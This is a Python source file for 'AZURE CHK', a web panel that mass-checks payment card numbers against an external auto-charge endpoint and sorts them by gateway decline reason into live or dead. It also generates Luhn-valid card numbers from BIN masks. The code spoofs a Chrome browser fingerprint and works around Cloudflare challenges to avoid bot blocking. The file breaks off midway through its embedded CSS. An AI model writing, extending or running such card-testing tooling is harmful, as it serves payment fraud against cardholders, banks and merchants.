#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
azure_suite.py — AZURE CHK + GERADOR num unico painel

- Mesmo endpoint, params e headers de XHR do site; hits checados antes de tudo.
- Veredito so com assinatura do gateway: corpo comeca em '#' e ecoa o cartao.
- Motivo lido do colchete por igualdade exata: 'exist' so com cartao real.
- Pre-flight obrigatorio com cartao de sonda antes de cada execucao.
- curl_cffi com fingerprint Chrome quando instalado; http.client como fallback.
- Gerador sem duplicadas, 1 cartao por linha, botao COLAR no CHK.
- Sessao por cookie: cada aba/navegador com estado e arquivos proprios.
- Escuta em 0.0.0.0 quando existe a variavel PORT (hospedagem).
"""

import argparse
import gzip
import http.client
import json
import os
import queue
import random
import re
import secrets
import shutil
import ssl
import threading
import time
import urllib.parse
import webbrowser
import zlib
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

try:
    from curl_cffi import requests as cffi_requests
    HAS_CFFI = True
except Exception:
    cffi_requests = None
    HAS_CFFI = False

HOST = "www.hchk.cards"
PATH = "/api_auto_charge.php"
UA = ("Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 (KHTML, like Gecko) "
      "Chrome/124.0.0.0 Mobile Safari/537.36")

PROBE_CARD = "4242424242424242|12|2030|123"
PROBE_TRIES = 2
PROBE_TIMEOUT = 25.0

BRAND_RE = re.compile(r"hchk\.cards", re.I)
BRAND_TO = "AZURE CHK"
TAG_ORDER = ("#cvv", "#ccn", "#3ds")

SID_RE = re.compile(r"[a-f0-9]{16}")

EXISTS_REASONS = {
    "INSUFFICIENT_FUNDS", "INSUFFICIENT_FUND", "NOT_ENOUGH_FUNDS",
    "INCORRECT_CVV", "INVALID_CVV", "CVV_MISMATCH", "CVV_INCORRECT",
    "INCORRECT_EXPIRY", "INVALID_EXPIRY", "EXPIRED_CARD", "CARD_EXPIRED",
    "EXPIRED", "INCORRECT_ZIP", "INCORRECT_ADDRESS", "AVS_MISMATCH",
    "RESTRICTED_CARD", "CALL_ISSUER", "APPROVE_WITH_ID",
}

DEAD_REASONS = {
    "CARD_DECLINED", "DECLINED", "DO_NOT_HONOR", "NOT_PERMITTED",
    "PICKUP_CARD", "LOST_CARD", "STOLEN_CARD", "INVALID_NUMBER",
    "FRAUD_SUSPECTED", "BLOCKED_CARD", "CLOSED_CARD",
}

REASON_RE = re.compile(r"\[([A-Za-z][A-Za-z0-9_]*)")

BAD_BODY = ("just a moment", "attention required", "cf-browser-verification",
            "cf_chl_opt", "enable javascript and cookies",
            "<!doctype", "<html", "<head", "<body",
            "error 429", "error 502", "error 503", "error 504",
            "too many requests", "rate limit", "bad gateway",
            "parameter 'cc' is missing")

READ_TIMEOUT = 90.0
CONN_TIMEOUT = 15.0
RETRIES = 3
HARD_MAX = 25

SITE_THREADS = 10
START_T = SITE_THREADS

CHK_TAGS = ("cvv", "ccn", "3ds", "exist", "dead", "err")
LIVES = ("cvv", "ccn", "3ds", "exist")
EPHEMERAL = ("dead", "err")
KEEP_CHK = 20000
KEEP_AUDIT = 6000
KEEP_GEN = 20000
GEN_SEEN_MAX = 200000
SAVE_CAP = 8192
SESS_MAX = 300
SESS_TTL = 21600

DIG = "0123456789"
RANDOM_TOKENS = {"", "random", "rand", "r", "aleatorio", "aleatório"}
NONE_TOKENS = {"none", "no", "sem", "-"}
MAX_QTY = 20000
BATCH = 150
MAX_BIN = 16

CTX = ssl.create_default_context()

def _data_dir():
    try:
        base = os.path.dirname(os.path.abspath(__file__))
    except NameError:
        base = os.getcwd()
    return os.path.join(base, "azure_data")

DATA_DIR = _data_dir()

def ensure_dir(path):
    try:
        os.makedirs(path, exist_ok=True)
    except OSError:
        pass

def _int(v, d):
    try:
        return int(v)
    except (TypeError, ValueError):
        return d

def brand(txt):
    return BRAND_RE.sub(BRAND_TO, txt) if txt else txt

def transport():
    return "curl_cffi" if HAS_CFFI else "http.client"

def is_gateway(body):
    if not body:
        return False
    low = body.lower()
    for m in BAD_BODY:
        if m in low:
            return False
    return True

def reason_of(body):
    """Motivo do gateway, lido do colchete. '[INSUFFICIENT_FUNDS $25.00]' -> INSUFFICIENT_FUNDS."""
    m = REASON_RE.search(body or "")
    return m.group(1).upper() if m else ""

def judge(body, cc, status):
    """Veredito so com assinatura do gateway: corpo comeca em '#' e ecoa o cartao."""
    b = (body or "").strip()
    if not b or status != 200:
        return "err"
    pan = cc.split("|", 1)[0]
    if not b.startswith("#") or pan not in b:
        return "err"

    low = b.lower()
    for m in TAG_ORDER:
        if m in low:
            return m[1:]

    r = reason_of(b)
    if r in EXISTS_REASONS:
        return "exist"
    if r in DEAD_REASONS:
        return "dead"
    if not r:
        return "dead"
    return "err"

def normalize(raw):
    """Aceita lista por linha OU bloco colado junto; descola CVV grudado no cartao seguinte."""
    out, seen = [], set()
    now = time.localtime()
    cy, cm = now.tm_year, now.tm_mon
    toks = re.findall(r"\d+", raw or "")
    pan = mm = yr = None
    i = 0

    def emit(cvv):
        if not cvv or len(cvv) < 3:
            return
        try:
            mm_i, yr_i = int(mm), int(yr)
        except (TypeError, ValueError):
            return
        if len(yr) == 2:
            yr_i = 2000 + yr_i
        if not 1 <= mm_i <= 12:
            return
        if yr_i > cy or (yr_i == cy and mm_i >= cm):
            k = f"{pan}|{mm_i:02d}|{yr_i}|{cvv}"
            if k not in seen:
                seen.add(k)
                out.append(k)

    while i < len(toks):
        t = toks[i]
        rest = ""
        if pan is None:
            if len(t) < 13:
                i += 1
                continue
            pan = t[:16]
        elif mm is None:
            mm = t[:2]
            rest = t[2:]
        elif yr is None:
            if len(t) >= 4 and t[:2] in ("19", "20"):
                yr = t[:4]
                rest = t[4:]
            else:
                yr = t[:2]
                rest = t[2:]
        else:
            n = 4 if pan[:2] in ("34", "37") else 3
            cvv = t[:n]
            rest = t[n:]
            emit(cvv)
            pan = mm = yr = None
        if rest:
            toks[i] = rest
        else:
            i += 1
    return out

# ================================================================ SESSAO
class Sess:
    """Estado isolado de um cliente: buckets, fila, conexoes, arquivos e stream."""

    def __init__(self, sid):
        self.sid = sid
        self.dir = os.path.join(DATA_DIR, sid)
        self.lock = threading.Lock()
        self.subs = []
        self.touched = time.time()

        self.stop = threading.Event()
        self.job = {"gen": 0}
        self.run = {"q": None, "gen": 0}
        self.ctl = {"target": START_T, "retries": RETRIES}
        self.state = {
            "running": False, "total": 0, "done": 0, "alive": 0, "conns": START_T,
            "rate": 0.0, "retries": 0, "t0": 0.0, "final_el": 0.0, "tls": "",
            "stats": {t: 0 for t in CHK_TAGS},
            "results": {t: [] for t in CHK_TAGS},
            "audit": [],
        }

        self.gstop = threading.Event()
        self.gjob = {"gen": 0}
        self.gseen = set()
        self.gstate = {
            "running": False, "total": 0, "done": 0, "lines": [],
            "meta": {"bin": "", "faixa": "", "formato": 2, "cvv": ""},
        }

        ensure_dir(self.dir)
        self.load()

    # ---- arquivos
    def pfile(self, name):
        return os.path.join(self.dir, name + ".txt")

    def load(self):
        for tag in CHK_TAGS:
            lines = self.load_lines(tag, KEEP_CHK) if tag in LIVES else []
            self.state["results"][tag] = lines
            self.state["stats"][tag] = len(lines)
        self.gstate["lines"] = self.load_lines("gen", KEEP_GEN)
        self.gseen.clear()
        for l in self.gstate["lines"]:
            self.gseen.add(l)

    def load_lines(self, name, limit=None):
        try:
            with open(self.pfile(name), "r", encoding="utf-8", errors="replace") as f:
                lines = [l.rstrip("\n") for l in f if l.strip()]
        except (FileNotFoundError, OSError):
            return []
        return lines[-limit:] if limit else lines

    def append_line(self, name, line):
        txt = (line or "").replace("\r", " ").replace("\n", " ").strip()
        if not txt:
            return
        try:
            with open(self.pfile(name), "a", encoding="utf-8") as f:
                f.write(txt[:SAVE_CAP] + "\n")
        except OSError:
            pass

    def remove_file(self, name):
        try:
            os.remove(self.pfile(name))
        except OSError:
            pass

    def elapsed(self):
        t0 = self.state["t0"]
        if t0:
            return round(time.time() - t0, 1)
        return round(self.state.get("final_el", 0.0), 1)

    def broadcast(self, ns, ev):
        ev["ns"] = ns
        d = json.dumps(ev)
        for s in list(self.subs):
            if s.dead:
                continue
            try:
                s.q.put_nowait(d)
            except queue.Full:
                pass

SESS_LOCK = threading.Lock()
SESSIONS = {}

def sess_get(sid):
    with SESS_LOCK:
        s = SESSIONS.get(sid)
        if s is None:
            if len(SESSIONS) >= SESS_MAX:
                idle = [(k, v) for k, v in SESSIONS.items()
                        if not v.state["running"] and not v.gstate["running"]]
                idle.sort(key=lambda kv: kv[1].touched)
                for k, _ in idle[:max(1, len(idle) // 4)]:
                    SESSIONS.pop(k, None)
            s = Sess(sid)
            SESSIONS[sid] = s
        s.touched = time.time()
        return s

def sess_gc():
    while True:
        time.sleep(600)
        now = time.time()
        mortos = []
        with SESS_LOCK:
            for k, v in list(SESSIONS.items()):
                if v.state["running"] or v.gstate["running"]:
                    continue
                if now - v.touched > SESS_TTL:
                    SESSIONS.pop(k, None)
                    mortos.append(v.dir)
        for d in mortos:
            shutil.rmtree(d, ignore_errors=True)

class Sub:
    __slots__ = ("q", "dead")

    def __init__(self):
        self.q = queue.Queue(maxsize=4000)
        self.dead = False

class Lane:
    """Conexao persistente + cookies, com fingerprint de Chrome via curl_cffi."""

    def __init__(self):
        self.c = None
        self.s = None
        self.cookie = {}

    def _hdrs(self):
        h = {"User-Agent": UA, "Accept": "*/*",
             "Accept-Language": "pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7",
             "Accept-Encoding": "identity",
             "Connection": "keep-alive",
             "X-Requested-With": "XMLHttpRequest",
             "Referer": f"https://{HOST}/"}
        if self.cookie:
            h["Cookie"] = "; ".join(f"{k}={v}" for k, v in self.cookie.items())
        return h

    def _grab_cookies(self, r):
        for k, v in r.getheaders():
            if k.lower() == "set-cookie":
                pair = v.split(";")[0]
                if "=" in pair:
                    n, val = pair.split("=", 1)
                    n = n.strip()
                    if n:
                        self.cookie[n] = val.strip()

    def _warm(self):
        c = http.client.HTTPSConnection(HOST, 443, timeout=CONN_TIMEOUT, context=CTX)
        try:
            c.connect()
            c.request("GET", "/", headers={"User-Agent": UA,
                                           "Accept": "text/html,*/*",
                                           "Accept-Encoding": "identity"})
            r = c.getresponse()
            r.read()
            self._grab_cookies(r)
        except Exception:
            pass
        finally:
            try:
                c.close()
            except Exception:
                pass

    def _open(self):
        if not self.cookie:
            self._warm()
        self.c = http.client.HTTPSConnection(HOST, 443, timeout=CONN_TIMEOUT, context=CTX)
        self.c.connect()
        self.c.sock.settimeout(READ_TIMEOUT)

    def close(self):
        if self.s is not None:
            try:
                self.s.close()
            except Exception:
                pass
            self.s = None
        if self.c:
            try:
                self.c.close()
            except Exception:
                pass
            self.c = None

    def _decode(self, data, enc):
        enc = (enc or "").lower()
        if "gzip" in enc:
            try:
                return gzip.decompress(data)
            except Exception:
                return data
        if "deflate" in enc:
            try:
                return zlib.decompress(data)
            except Exception:
                try:
                    return zlib.decompress(data, -zlib.MAX_WBITS)
                except Exception:
                    return data
        return data

    def _cffi(self, cc, timeout):
        url = f"https://{HOST}{PATH}?cc={urllib.parse.quote(cc, safe='')}"
        try:
            if self.s is None:
                self.s = cffi_requests.Session(impersonate="chrome")
                self.s.headers.update(self._hdrs())
                try:
                    self.s.get(f"https://{HOST}/", timeout=timeout)
                except Exception:
                    pass
            r = self.s.get(url, timeout=timeout, allow_redirects=True)
            body = (r.text or "")[:262144].strip()
            ct = r.headers.get("Content-Type") or ""
            if r.status_code in (403, 503) or "just a moment" in body.lower():
                self.close()
            return r.status_code, ct, body, ""
        except Exception as e:
            self.close()
            return 0, "", "", f"{type(e).__name__}: {e}"[:160]

    def _http(self, cc, timeout):
        target = f"{PATH}?cc={urllib.parse.quote(cc, safe='')}"
        try:
            if self.c is None:
                self._open()
            self.c.sock.settimeout(timeout)
            hop = 0
            while True:
                self.c.request("GET", target, headers=self._hdrs())
                r = self.c.getresponse()
                data = r.read()
                status = r.status
                ct = r.getheader("Content-Type") or ""
                loc = r.getheader("Location")
                enc = r.getheader("Content-Encoding")
                self._grab_cookies(r)
                if r.will_close:
                    self.close()
                if status in (301, 302, 303, 307, 308) and loc and hop < 4:
                    hop += 1
                    target = urllib.parse.urljoin(f"https://{HOST}/", loc)
                    if self.c is None:
                        self._open()
                        self.c.sock.settimeout(timeout)
                    continue
                break
            data = self._decode(data, enc)
            body = data[:262144].decode("utf-8", "replace").strip()
            if status in (403, 503) or "just a moment" in body.lower():
                self.cookie = {}
                self.close()
            return status, ct, body, ""
        except Exception as e:
            self.close()
            return 0, "", "", f"{type(e).__name__}: {e}"[:160]

    def fetch(self, cc, timeout=None):
        t = timeout or READ_TIMEOUT
        if HAS_CFFI:
            return self._cffi(cc, t)
        return self._http(cc, t)

def preflight():
    """Testa o site com cartao de sonda. Sem resposta assinada, nao libera."""
    lane = Lane()
    motivo = ""
    try:
        for i in range(PROBE_TRIES):
            status, ct, body, err = lane.fetch(PROBE_CARD, timeout=PROBE_TIMEOUT)
            if judge(body, PROBE_CARD, status) != "err":
                return True, ""
            motivo = (body or err or f"HTTP {status or 'sem resposta'}").strip()[:180]
            if i + 1 < PROBE_TRIES:
                time.sleep(0.6)
    finally:
        lane.close()
    return False, motivo or "sem resposta"

# ================================================================ CHK
def chk_worker(s, q, gen, idx):
    lane = Lane()
    st = s.state
    try:
        while not s.stop.is_set() and gen == s.job["gen"]:
            if idx >= s.ctl["target"]:
                return
            try:
                cc = q.get_nowait()
            except queue.Empty:
                return

            att = 0
            while True:
                att += 1
                t0 = time.time()
                status, ct, body, err = lane.fetch(cc)
                ms = int((time.time() - t0) * 1000)
                tag = judge(body, cc, status)
                retries = s.ctl["retries"]
                if tag != "err" or att > retries:
                    break
                if s.stop.is_set() or gen != s.job["gen"]:
                    break
                time.sleep(0.12 * att)

            if gen != s.job["gen"]:
                return

            if tag == "err":
                if not body:
                    line = f"[corpo vazio · HTTP {status or 'sem resposta'}]" + \
                           (f" {err}" if err else "")
                elif not is_gateway(body):
                    line = f"[bloqueio/HTML · HTTP {status}] {body[:300]}"
                else:
                    line = f"[fora do padrao · HTTP {status}] {body[:300]}"
            else:
                line = brand(body)

            rec = {"i": 0, "cc": cc, "tag": tag, "http": status, "ct": ct,
                   "ms": ms, "att": att,
                   "body": brand(body) or (err and f"<{err}>") or ""}

            with s.lock:
                if gen != s.job["gen"]:
                    return
                if tag in LIVES:
                    s.append_line(tag, line)
                st["done"] += 1
                st["stats"][tag] += 1
                st["results"][tag].append(line)
                if len(st["results"][tag]) > KEEP_CHK:
                    st["results"][tag] = st["results"][tag][-KEEP_CHK:]
                st["audit"].append(rec)
                if len(st["audit"]) > KEEP_AUDIT:
                    st["audit"] = st["audit"][-KEEP_AUDIT:]
                rec["i"] = st["done"]
                snap = {"done": st["done"], "total": st["total"],
                        "stats": dict(st["stats"]), "alive": st["alive"],
                        "conns": s.ctl["target"]}
            s.broadcast("chk", {"type": "result", "tag": tag, "line": line,
                                "rec": dict(rec), **snap})
    finally:
        lane.close()
        with s.lock:
            st["alive"] = max(0, st["alive"] - 1)

def spawn_worker(s, q, gen, idx):
    with s.lock:
        s.state["alive"] += 1
    try:
        threading.Thread(target=chk_worker, args=(s, q, gen, idx), daemon=True).start()
    except RuntimeError:
        with s.lock:
            s.state["alive"] = max(0, s.state["alive"] - 1)

def chk_watcher(s, q, gen, total):
    st = s.state
    last_done, last_t = 0, time.time()
    while not s.stop.is_set() and gen == s.job["gen"]:
        with s.lock:
            done = st["done"]
            alive = st["alive"]
        if done >= total:
            break
        if alive == 0 and q.empty():
            break
        now = time.time()
        if now - last_t >= 1.0:
            with s.lock:
                st["rate"] = round((done - last_done) / (now - last_t), 1)
            last_done, last_t = done, now
            s.broadcast("chk", {"type": "tick", "rate": st["rate"], "alive": alive,
                                "cool": False, "conns": s.ctl["target"],
                                "done": done, "total": total, "el": s.elapsed()})
        time.sleep(0.1)

    with s.lock:
        if gen != s.job["gen"]:
            return
        el = s.elapsed()
        st["final_el"] = el
        st["running"] = False
        st["rate"] = round(st["done"] / el, 1) if el > 0.5 else 0.0
        st["t0"] = 0.0
        snap = {"done": st["done"], "total": st["total"],
                "stats": dict(st["stats"]), "rate": st["rate"], "el": el}
    s.broadcast("chk", {"type": "done", **snap})

def chk_run_job(s, cards, workers):
    t0 = time.time()
    while s.state["alive"] > 0 and time.time() - t0 < 5:
        time.sleep(0.05)

    q = queue.Queue()
    for c in cards:
        q.put(c)

    for t in EPHEMERAL:
        s.remove_file(t)

    s.stop.clear()
    with s.lock:
        s.job["gen"] += 1
        gen = s.job["gen"]
        s.run["q"] = q
        s.run["gen"] = gen
        for t in EPHEMERAL:
            s.state["results"][t] = []
        s.state.update(running=True, total=len(cards), done=0, alive=0, rate=0.0,
                       retries=0, final_el=0.0)
        s.state["t0"] = time.time()
        s.state["stats"] = {t: len(s.state["results"].get(t, [])) for t in CHK_TAGS}
        s.state["audit"] = []
        s.ctl["target"] = workers
        s.state["conns"] = workers
    s.broadcast("chk", {"type": "clear", "tag": "dead"})
    s.broadcast("chk", {"type": "clear", "tag": "err"})
    s.broadcast("chk", {"type": "clear", "tag": "raw"})
    s.broadcast("chk", {"type": "started", "total": len(cards)})

    for i in range(workers):
        spawn_worker(s, q, gen, i)

    threading.Thread(target=chk_watcher, args=(s, q, gen, len(cards)), daemon=True).start()

def set_power(s, v):
    v = max(1, min(HARD_MAX, _int(v, START_T)))
    with s.lock:
        old = s.ctl["target"]
        s.ctl["target"] = v
        s.state["conns"] = v
        running = s.state["running"]
        q = s.run["q"]
        gen = s.run["gen"]
    if running and q is not None and v > old and gen == s.job["gen"]:
        for i in range(old, v):
            spawn_worker(s, q, gen, i)

def set_retries(s, v):
    with s.lock:
        s.ctl["retries"] = max(0, min(8, _int(v, RETRIES)))

def chk_stop(s):
    was = s.state["running"]
    s.stop.set()
    with s.lock:
        s.job["gen"] += 1
        el = s.elapsed()
        s.state["final_el"] = el
        s.state["running"] = False
        s.state["rate"] = round(s.state["done"] / el, 1) if el > 0.5 else 0.0
        s.state["t0"] = 0.0
        snap = {"done": s.state["done"], "total": s.state["total"],
                "stats": dict(s.state["stats"]), "rate": s.state["rate"], "el": el}
    if was:
        s.broadcast("chk", {"type": "done", **snap})

def clear_tag(s, tag):
    if tag not in CHK_TAGS and tag != "raw":
        return
    with s.lock:
        if tag == "raw":
            s.state["audit"] = []
        else:
            s.state["results"][tag] = []
            s.state["stats"][tag] = 0
    if tag in LIVES:
        s.remove_file(tag)
    s.broadcast("chk", {"type": "clear", "tag": tag})

def chk_clear(s):
    for t in EPHEMERAL:
        clear_tag(s, t)

def chk_wipe(s):
    chk_stop(s)
    with s.lock:
        for t in CHK_TAGS:
            s.state["results"][t] = []
            s.state["stats"][t] = 0
        s.state["audit"] = []
        s.state.update(done=0, total=0, alive=0, rate=0.0, final_el=0.0)
    for t in CHK_TAGS:
        s.remove_file(t)
    s.broadcast("chk", {"type": "wipe"})

# ================================================================ GERADOR
def digito_luhn(payload):
    total = 0
    for i, ch in enumerate(reversed(payload)):
        d = int(ch)
        if i % 2 == 0:
            d *= 2
            if d > 9:
                d -= 9
        total += d
    return str((10 - total % 10) % 10)

def parse_meses(txt):
    t = (txt or "").strip().lower()
    if t in RANDOM_TOKENS:
        return list(range(1, 13))
    if "," in t:
        vals = [int(p) for p in t.split(",") if p.strip()]
    elif "-" in t:
        a, b = (int(x) for x in t.split("-", 1))
        vals = list(range(a, b + 1)) if a <= b else list(range(a, 13)) + list(range(1, b + 1))
    else:
        vals = [int(t)]
    for v in vals:
        if not 1 <= v <= 12:
            raise ValueError(f"mes invalido: {v}")
    return vals

def _norm_ano(y):
    return 2000 + (y % 100 if y >= 100 else y)

def parse_anos(txt):
    t = (txt or "").strip().lower()
    if t in RANDOM_TOKENS:
        a, b = 2026, 2035
    elif "-" in t:
        a, b = (int(x) for x in t.split("-", 1))
        a, b = _norm_ano(a), _norm_ano(b)
        if a > b:
            a, b = b, a
    else:
        a = b = _norm_ano(int(t))
    if not 2000 <= a <= 2100:
        raise ValueError("ano fora da faixa")
    return list(range(a, b + 1))

def _meses_from(d):
    lst = d.get("months")
    if isinstance(lst, list) and lst:
        vals = sorted({_int(v, 0) for v in lst})
        vals = [v for v in vals if 1 <= v <= 12]
        if not vals:
            raise ValueError("mes invalido")
        return vals
    return parse_meses(d.get("month"))

def _anos_from(d):
    lst = d.get("years")
    if isinstance(lst, list) and lst:
        vals = sorted({_norm_ano(_int(v, 0)) for v in lst})
        vals = [v for v in vals if 2000 <= v <= 2100]
        if not vals:
            raise ValueError("ano invalido")
        return vals
    return parse_anos(d.get("year"))

def parse_cvv(txt, bin_mask):
    t = (txt or "").strip().lower()
    if t in NONE_TOKENS:
        return "sem", "", "sem"
    if t in RANDOM_TOKENS:
        n = 4 if bin_mask.startswith(("34", "37")) else 3
        return "random", "", f"random {n}d"
    if not t.isdigit() or not 3 <= len(t) <= 4:
        raise ValueError("CVV deve ter 3-4 digitos, 'random' ou '-'")
    return "fixo", t, t

def montar_cfg(d):
    bin_mask = (d.get("bin") or "").strip()
    if not bin_mask:
        raise ValueError("informe o BIN")
    if len(bin_mask) > MAX_BIN:
        raise ValueError(f"BIN maximo de {MAX_BIN} digitos")
    if not all(c.isdigit() or c.lower() == "x" for c in bin_mask):
        raise ValueError("BIN so aceita digitos e 'x'")

    qty = int(d.get("qty") or 0)
    if not 1 <= qty <= MAX_QTY:
        raise ValueError(f"quantidade entre 1 e {MAX_QTY}")

    fmt = 4 if int(d.get("year_fmt") or 2) == 4 else 2
    meses = _meses_from(d)
    anos = _anos_from(d)
    cvv_modo, cvv_fixo, cvv_txt = parse_cvv(d.get("cvv"), bin_mask)

    return {
        "bin_mask": bin_mask, "qty": qty, "fmt": fmt,
        "meses": meses, "anos": anos,
        "cvv_modo": cvv_modo, "cvv_fixo": cvv_fixo,
        "meta": {
            "bin": bin_mask,
            "faixa": f"{anos[0]}-{anos[-1]}" if len(anos) > 1 else str(anos[0]),
            "formato": fmt, "cvv": cvv_txt,
        },
    }

def build_card(cfg):
    tamanho = max(16, len(cfg["bin_mask"]))
    alvo = tamanho - 1
    chars = []
    for ch in cfg["bin_mask"]:
        chars.append(random.choice(DIG) if ch.lower() == "x" else ch)
    while len(chars) < alvo:
        chars.append(random.choice(DIG))
    payload = "".join(chars[:alvo])
    numero = payload + digito_luhn(payload)

    mes = random.choice(cfg["meses"])
    ano = random.choice(cfg["anos"])
    ano_txt = f"{ano:04d}" if cfg["fmt"] == 4 else f"{ano % 100:02d}"

    linha = f"{numero}|{mes:02d}|{ano_txt}"
    if cfg["cvv_modo"] == "random":
        n = 4 if numero[:2] in ("34", "37") else 3
        linha += "|" + "".join(random.choice(DIG) for _ in range(n))
    elif cfg["cvv_modo"] == "fixo":
        linha += "|" + cfg["cvv_fixo"]
    return numero, linha

def gen_poda(s):
    if len(s.gseen) > GEN_SEEN_MAX:
        s.gseen.clear()
        for l in s.gstate["lines"][-KEEP_GEN:]:
            s.gseen.add(l)

def gen_run_job(s, cfg):
    qty = cfg["qty"]
    gs = s.gstate
    with s.lock:
        s.gjob["gen"] += 1
        gs.update(running=True, total=qty, done=0, lines=[], meta=cfg["meta"])
    s.gstop.clear()
    erro = ""
    try:
        while True:
            with s.lock:
                faltam = qty - gs["done"]
            if faltam <= 0 or s.gstop.is_set():
                break
            need = min(BATCH, faltam)
            lote, guarda = [], 0
            while len(lote) < need and guarda < need * 400:
                guarda += 1
                _, linha = build_card(cfg)
                if linha in s.gseen:
                    continue
                s.gseen.add(linha)
                lote.append(linha)
            if not lote:
                for _ in range(need):
                    _, linha = build_card(cfg)
                    lote.append(linha)
            gen_poda(s)
            for linha in lote:
                s.append_line("gen", linha)
            with s.lock:
                gs["lines"].extend(lote)
                if len(gs["lines"]) > KEEP_GEN:
                    gs["lines"] = gs["lines"][-KEEP_GEN:]
                gs["done"] = gs["done"] + len(lote)
                snap = {"done": gs["done"], "total": gs["total"]}
            s.broadcast("gen", {"type": "batch", "lines": lote, **snap})
            if gs["done"] < qty:
                time.sleep(0.012)
    except Exception as e:
        erro = f"{type(e).__name__}: {e}"[:200]
    finally:
        with s.lock:
            gs["running"] = False
            snap = {"done": gs["done"], "total": gs["total"]}
        if erro:
            snap["err"] = erro
        s.broadcast("gen", {"type": "done", **snap})

def gen_stop(s):
    s.gstop.set()
    with s.lock:
        s.gstate["running"] = False

def gen_wipe(s):
    gen_stop(s)
    with s.lock:
        s.gstate["lines"] = []
        s.gstate["done"] = 0
        s.gstate["total"] = 0
    s.gseen.clear()
    s.remove_file("gen")
    # ================================================================ PAGINA
PAGE = r"""<!doctype html>
<html lang="pt-BR"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,viewport-fit=cover">
<title>AZURE CHK</title>
<style>
:root{--card:rgba(18,14,34,.62);--line:rgba(255,255,255,.07);--txt:#e6e9f2;--mut:#8b86a3;
--acc:#00d9ff;--cvv:#00ff85;--ccn:#00e5ff;--tds:#c46bff;--exi:#ff9f43;--dead:#ff3d6e;
--err:#ffc93c;--bad:#ff3d6e;--warn:#ffc93c}
*{box-sizing:border-box;margin:0;padding:0;-webkit-tap-highlight-color:transparent}
html,body{max-width:100%;overflow-x:hidden}
body{min-height:100vh;background:radial-gradient(circle at 30% 0%,#150f2e,#05040b 60%);color:var(--txt);
font:15px/1.45 system-ui,sans-serif;padding:12px 12px 28px;-webkit-text-size-adjust:100%}
body:before{content:"";position:fixed;width:420px;height:420px;border-radius:50%;
background:rgba(120,60,255,.18);filter:blur(130px);top:-120px;left:-100px;pointer-events:none}
.wrap{max-width:1180px;margin:0 auto;display:flex;flex-direction:column;gap:9px;position:relative}
.top{display:flex;align-items:center;justify-content:space-between;gap:9px}
h1{font-size:.95rem;letter-spacing:4px;font-weight:800}
h1 span{color:var(--acc);text-shadow:0 0 14px rgba(0,217,255,.6)}
#nav{flex:0 0 auto;width:auto;padding:11px 15px;font-size:.66rem;
background:linear-gradient(135deg,#6f42c1,#3d2470);border:1px solid rgba(196,107,255,.3)}
body.gen #nav{background:linear-gradient(135deg,#00c6ff,#0064ff);border-color:rgba(0,217,255,.35)}
#pane-chk,#pane-gen{display:flex;flex-direction:column;gap:9px}
#pane-gen{display:none}
body.gen #pane-chk{display:none}
body.gen #pane-gen{display:flex}
.grid{display:grid;grid-template-columns:1.6fr 1fr;gap:9px}
.card{background:var(--card);border:1px solid var(--line);border-radius:14px;padding:12px;
backdrop-filter:blur(14px);box-shadow:0 14px 40px rgba(0,0,0,.55);overflow:hidden;min-width:0}
textarea{width:100%;height:150px;resize:vertical;background:rgba(2,1,7,.72);
border:1px solid rgba(0,217,255,.22);border-radius:10px;color:#00ffcc;
font:14px/1.45 ui-monospace,monospace;padding:11px;outline:none;text-align:left;
white-space:pre;overflow-x:auto;letter-spacing:.3px}
textarea:focus{border-color:var(--acc)}
input.f{display:block;width:100%;background:rgba(2,1,7,.72);border:1px solid rgba(0,217,255,.22);
border-radius:10px;color:#00ffcc;font:16px ui-monospace,monospace;padding:12px 9px;
outline:none;text-align:center;min-width:0}
input.f:focus{border-color:var(--acc)}
.lbl{display:block;font:700 .58rem system-ui;letter-spacing:1px;text-transform:uppercase;
color:var(--mut);margin-bottom:4px}
.seg{display:grid;grid-template-columns:1fr 1fr;gap:5px;background:rgba(2,1,7,.55);
padding:4px;border-radius:10px;border:1px solid var(--line)}
.seg button{background:0;border:0;padding:12px 4px;border-radius:8px;color:var(--mut);
font:800 .64rem system-ui;letter-spacing:.5px;text-transform:uppercase}
.seg button.on{background:#191336;color:var(--acc)}
.fw{position:relative}
.fw .f{padding-right:38px}
.xbtn{position:absolute;right:6px;top:50%;transform:translateY(-50%);width:28px;height:28px;
border-radius:8px;background:rgba(255,255,255,.06);color:var(--mut);font-size:1.05rem;padding:0;
min-width:0;flex:0 0 auto;line-height:1;display:flex;align-items:center;justify-content:center}
.xbtn:active{background:rgba(0,217,255,.2);color:var(--acc)}
.selwrap{position:relative}
select.f{display:block;width:100%;background:rgba(2,1,7,.72);border:1px solid rgba(0,217,255,.22);
border-radius:10px;color:#00ffcc;font:16px ui-monospace,monospace;padding:12px 38px 12px 12px;
outline:none;min-width:0;appearance:none;-webkit-appearance:none;background-image:none;text-align:left}
select.f:focus{border-color:var(--acc)}
select.f option{background:#0b0818;color:#cfe9f2}
.chev{position:absolute;right:13px;top:50%;transform:translateY(-50%);pointer-events:none;
color:var(--mut);font-size:.62rem;line-height:1}
.field{position:relative;margin-top:16px}
.field .lbl{position:absolute;top:-7px;left:10px;margin:0;padding:0 6px;background:#130f22;
border-radius:4px;z-index:2;font-size:.52rem}
.row{display:flex;gap:7px;margin-top:9px;flex-wrap:wrap}
.row3{display:grid;grid-template-columns:1fr 1fr 1fr;gap:7px;margin-top:7px}
button{border:0;border-radius:10px;cursor:pointer;padding:14px 8px;font-weight:800;
letter-spacing:.8px;font-size:.75rem;text-transform:uppercase;color:#fff;flex:1;min-width:96px}
#go,#g-go{background:linear-gradient(135deg,#00c6ff,#0064ff)}
#stop,#g-stop{background:linear-gradient(135deg,#f857a6,#ff4d4d)}
#clr,#org{background:linear-gradient(135deg,#6f42c1,#3d2470)}
#paste,#g-copy{background:linear-gradient(135deg,#00b36b,#007a48)}
#g-clr{background:linear-gradient(135deg,#333,#1b1b1b)}
#g-exp{background:linear-gradient(135deg,#6f42c1,#3d2470)}
#bin-paste{background:rgba(0,217,255,.12);color:var(--acc);
border:1px solid rgba(0,217,255,.35);padding:12px 8px;font-size:.66rem}
#bin-paste:active{background:rgba(0,217,255,.3)}
button:disabled{background:#1b1729!important;color:#4b4560;cursor:not-allowed}
.slide{margin-top:12px}
.slhead{display:flex;justify-content:space-between;align-items:center;
